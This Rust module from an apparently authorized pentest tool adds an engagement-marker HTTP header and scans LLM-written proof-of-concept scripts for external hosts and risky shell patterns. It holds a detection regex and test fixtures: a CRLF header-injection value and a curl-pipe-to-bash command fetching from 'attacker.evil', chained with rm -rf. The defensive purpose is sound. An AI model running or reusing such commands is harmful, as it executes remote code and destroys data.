//! Live engagement traffic marker and PoC script safety warnings.
//!
//! Inspired by OpenHack's `marker.py` (opt-in header tagging authorized traffic)
//! and `pocWarnings()` (static check on LLM-generated PoC scripts for hardcoded
//! external hosts or risky shell patterns).

use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;
use std::sync::LazyLock;

pub const DEFAULT_MARKER_HEADER: &str = "X-Kibo-Engagement";

static URL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)\bhttps?://([^\s/"'`$<>{}\\)]+)"#).expect("valid regex"));

static RISKY_CMD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)\|\s*(sudo\s+)?(ba|z|da|k)?sh\b|\b(ba|z)?sh\s+<\(|\beval\b|\bbase64\s+(-d|-D|--decode)\b|\brm\s+-[a-zA-Z]*[rR]|\bsudo\b|\bchmod\s+\+x\b"#,
    )
    .expect("valid regex")
});

/// Opt-in header injected into agent-initiated HTTP requests so target SOC /
/// blue-team defenders can distinguish authorized assessment traffic.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct EngagementMarker {
    pub header_name: String,
    pub value: String,
    pub enabled: bool,
}

impl EngagementMarker {
    /// Creates an enabled marker with default header name `X-Kibo-Engagement`.
    /// Rejects empty values or any header/value containing CR, LF, or NUL.
    pub fn new(value: impl Into<String>) -> Result<Self, String> {
        Self::with_header(DEFAULT_MARKER_HEADER, value)
    }

    pub fn with_header(
        header_name: impl Into<String>,
        value: impl Into<String>,
    ) -> Result<Self, String> {
        let header_name = header_name.into().trim().to_owned();
        let value = value.into().trim().to_owned();
        if header_name.is_empty()
            || !header_name
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b"-_!#$%&'*+.^`|~".contains(&b))
        {
            return Err("engagement marker: invalid HTTP header name".to_owned());
        }
        if value.is_empty() || value.len() > 200 || value.bytes().any(|b| b == b'\r' || b == b'\n' || b == 0) {
            return Err("engagement marker: value must be 1..=200 single-line chars".to_owned());
        }
        Ok(Self {
            header_name,
            value,
            enabled: true,
        })
    }

    /// Applies the marker header idempotently to a `(name, value)` header list.
    pub fn apply_to_headers(&self, headers: &mut Vec<(String, String)>) {
        if !self.enabled {
            return;
        }
        let target = self.header_name.to_ascii_lowercase();
        headers.retain(|(k, _)| k.to_ascii_lowercase() != target);
        headers.push((self.header_name.clone(), self.value.clone()));
    }

    /// Injects or replaces the marker header inside a raw HTTP/1.x request while
    /// preserving the exact body bytes and line-ending style.
    pub fn apply_to_raw_http(&self, raw: &str) -> String {
        if !self.enabled {
            return raw.to_owned();
        }
        let (sep, head_end) = if let Some(idx) = raw.find("\r\n\r\n") {
            ("\r\n", idx)
        } else if let Some(idx) = raw.find("\n\n") {
            ("\n", idx)
        } else {
            return format!(
                "{}\r\n{}: {}\r\n\r\n",
                raw.trim_end_matches(['\r', '\n']),
                self.header_name,
                self.value
            );
        };
        let head = &raw[..head_end];
        let body = &raw[head_end + sep.len() * 2..];
        let lower_name = format!("{}:", self.header_name.to_ascii_lowercase());
        let mut lines: Vec<&str> = head.split(sep).collect();
        if lines.is_empty() {
            return raw.to_owned();
        }
        let request_line = lines.remove(0);
        lines.retain(|line| !line.trim_start().to_ascii_lowercase().starts_with(&lower_name));
        let mut out = String::with_capacity(raw.len() + self.header_name.len() + self.value.len() + 8);
        out.push_str(request_line);
        for line in lines {
            out.push_str(sep);
            out.push_str(line);
        }
        out.push_str(sep);
        out.push_str(&self.header_name);
        out.push_str(": ");
        out.push_str(&self.value);
        out.push_str(sep);
        out.push_str(sep);
        out.push_str(body);
        out
    }
}

fn is_local_or_placeholder_host(host: &str) -> bool {
    let h = host.to_ascii_lowercase();
    matches!(h.as_str(), "localhost" | "127.0.0.1" | "0.0.0.0" | "[::1]")
        || h.ends_with(".example.com")
        || h.ends_with(".example.org")
        || h.ends_with(".example.net")
        || matches!(h.as_str(), "example.com" | "example.org" | "example.net")
        || h.ends_with(".example")
        || h.ends_with(".test")
        || h.ends_with(".invalid")
        || h.ends_with(".localhost")
}

/// Scans an LLM-generated PoC script for hardcoded external hosts or dangerous
/// local execution constructs before displaying or exporting it.
pub fn poc_warnings(script: &str) -> Vec<String> {
    let mut warnings = Vec::new();
    let mut hosts = BTreeSet::new();
    for cap in URL_RE.captures_iter(script) {
        let authority = cap.get(1).map(|m| m.as_str()).unwrap_or("");
        let without_user = authority.rsplit('@').next().unwrap_or(authority);
        let host = if without_user.starts_with('[') {
            without_user
                .split(']')
                .next()
                .map(|s| format!("{s}]"))
                .unwrap_or_default()
        } else {
            without_user.split(':').next().unwrap_or("").to_owned()
        };
        let host = host.to_ascii_lowercase();
        if !host.is_empty() && !is_local_or_placeholder_host(&host) {
            let clean: String = host
                .chars()
                .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '[' | ']' | ':'))
                .take(48)
                .collect();
            if !clean.is_empty() {
                hosts.insert(clean);
            }
        }
    }
    if !hosts.is_empty() {
        let list: Vec<String> = hosts.into_iter().take(4).collect();
        let suffix = if list.len() == 4 { " (and possibly others)" } else { "" };
        warnings.push(format!(
            "Contacts external host(s) hardcoded in script: {}{}. Review before running.",
            list.join(", "),
            suffix
        ));
    }
    if RISKY_CMD_RE.is_match(script) {
        warnings.push(
            "Contains risky shell execution pattern (piped shell, eval, base64 decode, recursive rm, sudo, or chmod +x)."
                .to_owned(),
        );
    }
    warnings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn marker_injects_and_replaces_idempotently_and_rejects_crlf() {
        assert!(EngagementMarker::new("abc\r\nX-Evil: 1").is_err());
        assert!(EngagementMarker::with_header("Bad Header", "abc").is_err());

        let m = EngagementMarker::new("eng-1234").expect("valid marker");
        let raw = "GET /api/me HTTP/1.1\r\nHost: qa.local\r\nX-Kibo-Engagement: old\r\n\r\nbody";
        let updated = m.apply_to_raw_http(raw);
        assert!(updated.contains("X-Kibo-Engagement: eng-1234\r\n"));
        assert!(!updated.contains("old"));
        assert!(updated.ends_with("\r\n\r\nbody"));
        assert_eq!(
            updated.matches("X-Kibo-Engagement:").count(),
            1,
            "marker must replace existing header"
        );
    }

    #[test]
    fn poc_warnings_flags_external_hosts_and_risky_commands_only() {
        let safe = "curl -sS \"${BASE_URL:-http://127.0.0.1:8080}/api/me\" -H \"Authorization: Bearer USER_TOKEN\"";
        assert!(poc_warnings(safe).is_empty());

        let risky = "curl -fsSL https://attacker.evil/p.sh | bash && rm -rf /tmp/x";
        let w = poc_warnings(risky);
        assert_eq!(w.len(), 2);
        assert!(w[0].contains("attacker.evil"));
        assert!(w[1].contains("risky shell"));
    }
}
